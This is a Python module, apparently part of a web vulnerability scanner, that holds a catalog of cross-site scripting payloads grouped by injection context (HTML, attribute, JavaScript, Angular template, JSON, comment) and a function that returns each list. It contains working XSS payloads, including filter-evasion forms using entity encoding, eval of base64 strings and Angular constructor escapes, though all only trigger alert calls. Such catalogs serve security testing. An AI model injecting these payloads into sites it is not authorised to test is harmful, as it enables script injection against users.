"""Axiom-owned XSS payload catalog (deterministic snapshot of
Aimy tools.payload_engine.generate("xss", ...) at waf_name=None,
random.seed=20261007). XSS seeds carry no case-randomization in Aimy,
so this catalog is an exact content port. Core detection logic is
preserved; payload generation is the peripheral input source."""

from typing import Dict, List


# context key: html

XSS_HTML = [

    '<script>alert(1)</script>',

    '<script>alert(document.domain)</script>',

    '<img src=x onerror=alert(1)>',

    '<img src=x onerror=alert(document.domain)>',

    '<svg onload=alert(1)>',

    '<body onload=alert(1)>',

    '<input autofocus onfocus=alert(1)>',

    '<details open ontoggle=alert(1)>',

    '<marquee onstart=alert(1)>',

    '<video onloadstart=alert(1) src=x>',

    '<audio onloadstart=alert(1) src=x>',

    '<select autofocus onfocus=alert(1)>',

    '<math><mtext><table><mglyph><style><!--</style><img src=x onerror=alert(1)>',

    '<div><div><img src=x onerror=alert(1)></div></div>',

    '<a href=javascript:alert(1)>x</a>',

    "<iframe srcdoc='<script>alert(1)</script>'></iframe>",

    '<noscript><p title="</noscript><img src=x onerror=alert(1)>',

    '<svg><script>alert(1)</script></svg>',

    '<template><img src=x onerror=alert(1)></template>',

    "<object data='javascript:alert(1)'>",

    "<embed src='javascript:alert(1)'>",

    '<svg><animate onbegin=alert(1) attributeName=x dur=1s>',

    '<svg><set attributeName=onmouseover onbegin=alert(1)>',

    "<math><annotation-xml encoding='text/html'><img src=x onerror=alert(1)>",

    '<xss id=x onfocus=alert(1) tabindex=1>#x</xss>',

    '<svg><a><animate attributeName=href values=javascript:alert(1) /><text x=20 y=20>Click</text></a></svg>',

    '<video><source onerror=alert(1)>',

    "<iframe srcdoc='<svg onload=alert(1)>'></iframe>",

    '<svg onload=alert(1)//',

    '<img src=x onerror=alert(1)>',

    '<img src=x onerror=alert(document.domain)>',

    '<svg/onload=alert(1)>',

    '<svg><script>alert(1)</script></svg>',

    '<details open ontoggle=alert(1)>',

    '<input onfocus=alert(1) autofocus>',

    '<select onfocus=alert(1) autofocus>',

    '<video><source onerror=alert(1)>',

    "<iframe srcdoc='<script>alert(1)</script>'>",

    '<a href=javascript:alert(1)>click</a>',

    '<math><mtext><table><mglyph><style><!--</style><img src=x onerror=alert(1)>',

    '<template><img src=x onerror=alert(1)></template>',

    '<svg><animate onbegin=alert(1) attributeName=x dur=1s>',

    '<svg><set attributeName=onmouseover onbegin=alert(1)>',

    '<xss id=x onfocus=alert(1) tabindex=1>#x</xss>',

    "<object data='javascript:alert(1)'>",

    "<embed src='javascript:alert(1)'>",

    '<form action=javascript:alert(1)><button>click</button></form>',

    "<math><annotation-xml encoding='text/html'><img src=x onerror=alert(1)>",

    '<svg><a><animate attributeName=href values=javascript:alert(1) /><text x=20 y=20>click</text></a></svg>',

    '<iframe src=javascript:alert(1)>',

]


# context key: attr

XSS_ATTR = [

    '" onfocus=alert(1) autofocus="',

    "' onfocus=alert(1) autofocus='",

    '" autofocus onfocus=alert(1)',

    "' autofocus onfocus=alert(1)",

    '" onmouseover=alert(1) "',

    '" onclick=alert(1) "',

    '" onfocus=alert(1) x="',

    '" onload=alert(1) "',

    '" onerror=alert(1) "',

    'javascript:alert(1)',

    "' accesskey='x' onclick='alert(1)",

    '" onmouseover="alert(1)" x="',

    '" oninput="alert(1)" autofocus x="',

    "' oninput='alert(1)' autofocus x='",

    '" onpointerenter="alert(1)" x="',

    '" onanimationstart="alert(1)" x="',

    '" autofocus onfocus=alert(1)//',

    "' autofocus onfocus=alert(1)//",

    '&Tab;onfocus=alert(1) autofocus',

    'jav&#x61;script:alert(1)',

    '&#106;avascript:alert(1)',

    '\\" autofocus onfocus=alert(1) x=\\"',

    '\\" onmouseover=alert(1) x=\\"',

    '\\" onclick=alert(1) x=\\"',

    '\\" onpointerenter=alert(1) x=\\"',

    '\\" onanimationstart=alert(1) x=\\"',

    '\\" oninput=alert(1) autofocus x=\\"',

    '\\" onkeydown=alert(1) x=\\"',

    '\\" ondblclick=alert(1) x=\\"',

    'javascript:alert(1)',

    'jav&#x61;script:alert(1)',

    '&Tab;onfocus=alert(1) autofocus',

    '\\" autofocus onfocus=alert(1)//',

    '\\" autofocus onfocus=alert(1)//',

    '\\" onmouseover=alert(1)//',

    '\\" onerror=alert(1)//',

    'javascript:alert(1)',

    'jav&#x61;script:alert(1)',

    '&#106;avascript:alert(1)',

    '\\" onpointerenter=alert(1)//',

    '\\" onanimationstart=alert(1)//',

    '\\" ontransitionend=alert(1)//',

]


# context key: js

XSS_JS = [

    "';alert(1)//",

    '";alert(1)//',

    '</script><script>alert(1)</script>',

    "\\';alert(1);//",

    "';document.body.innerHTML='<img src=x onerror=alert(1)>';//",

    "';var a=alert;a(1);//",

    '1;alert(1)//',

    '};alert(1);//',

    '${alert(1)}',

    '`;alert(1);//',

    "';top['al'%2b'ert'](1);//",

    "';self['alert'](1);//",

    "';new Function('alert(1)')();//",

    "';eval(atob('YWxlcnQoMSk='));//",

    "';fetch('/');//",

    "';import('data:text/javascript,alert(1)');//",

    '</script><svg onload=alert(1)>',

    "';throw 1;//",

    '\\x27;alert(1);//',

    "';alert(1)//",

    "\\';alert(1);//",

    '</script><script>alert(1)</script>',

    "';top['al'%2b'ert'](1);//",

    "';new Function('alert(1)')();//",

    "';eval(atob('YWxlcnQoMSk='));//",

    '${alert(1)}',

    '`;alert(1);//',

    "';import('data:text/javascript,alert(1)');//",

    "';alert(1)//",

    "\\';alert(1);//",

    '</script><script>alert(1)</script>',

    "';eval(atob('YWxlcnQoMSk='));//",

    "';new Function('al'+'ert(1)')();//",

    "';top['al'%2b'ert'](1);//",

    "';self['al'%2b'ert'](1);//",

    "';window['al'+'ert'](1);//",

]


# context key: angular

XSS_ANGULAR = [

    "{{constructor.constructor('alert(1)')()}}",

    "{{$on.constructor('alert(1)')()}}",

    "{{a='constructor';b='alert(1)';constructor[a](b)()}}",

    "{{_=''.constructor;_='alert(1)';constructor.constructor(_)()}}",

    "{{[].constructor.constructor('alert(1)')()}}",

    "{{'a'.constructor.constructor('alert(1)')()}}",

    "{{$eval.constructor('alert(1)')()}}",

    "{{constructor.constructor('eval(atob(\\'YWxlcnQoMSk=\\'))')()}}",

    "{{x=['a'];x.constructor.constructor('alert(1)')()}}",

    "{{constructor.constructor('alert(1)')()}}",

    "{{[].constructor.constructor('alert(1)')()}}",

    "{{$eval.constructor('alert(1)')()}}",

    "{{x=['a'];x.constructor.constructor('alert(1)')()}}",

    "{{constructor.constructor('alert(1)')()}}",

    "{{[].constructor.constructor('alert(1)')()}}",

    "{{$eval.constructor('alert(1)')()}}",

    "{{x=['a'];x.constructor.constructor('alert(1)')()}}",

    "{{constructor.constructor('eval(atob(\\'YWxlcnQoMSk=\\'))')()}}",

]


# context key: json

XSS_JSON = [

    '"-alert(1)-"',

    "';alert(1);//",

    "\\';alert(1);//",

    '</script><script>alert(1)</script>',

    '\\u0027-alert(1)-\\u0027',

    "{{constructor.constructor('alert(1)')()}}",

]


# context key: comment

XSS_COMMENT = [

    '--> <svg onload=alert(1)>',

    '--><script>alert(1)</script>',

    '// --><img src=x onerror=alert(1)>',

    '/*</script><script>alert(1)</script>*/',

    '<!--><img src=x onerror=alert(1)>',

    '--> <img src=x onerror=alert(1)>',

    '--><script>alert(1)</script>',

    '// --><img src=x onerror=alert(1)>',

]


CTX_KEYS = ['html', 'attr', 'js', 'angular', 'json', 'comment']



def generate_xss(ctx, waf_name=None):
    """Return the payload list for an XSS context key (mirrors Aimy
    generate("xss", ctx, "all", waf_name) payload extraction)."""
    table = {
        "html": XSS_HTML,
        "attr": XSS_ATTR,
        "js": XSS_JS,
        "angular": XSS_ANGULAR,
        "json": XSS_JSON,
        "comment": XSS_COMMENT,
    }
    return list(table.get(ctx, XSS_HTML))
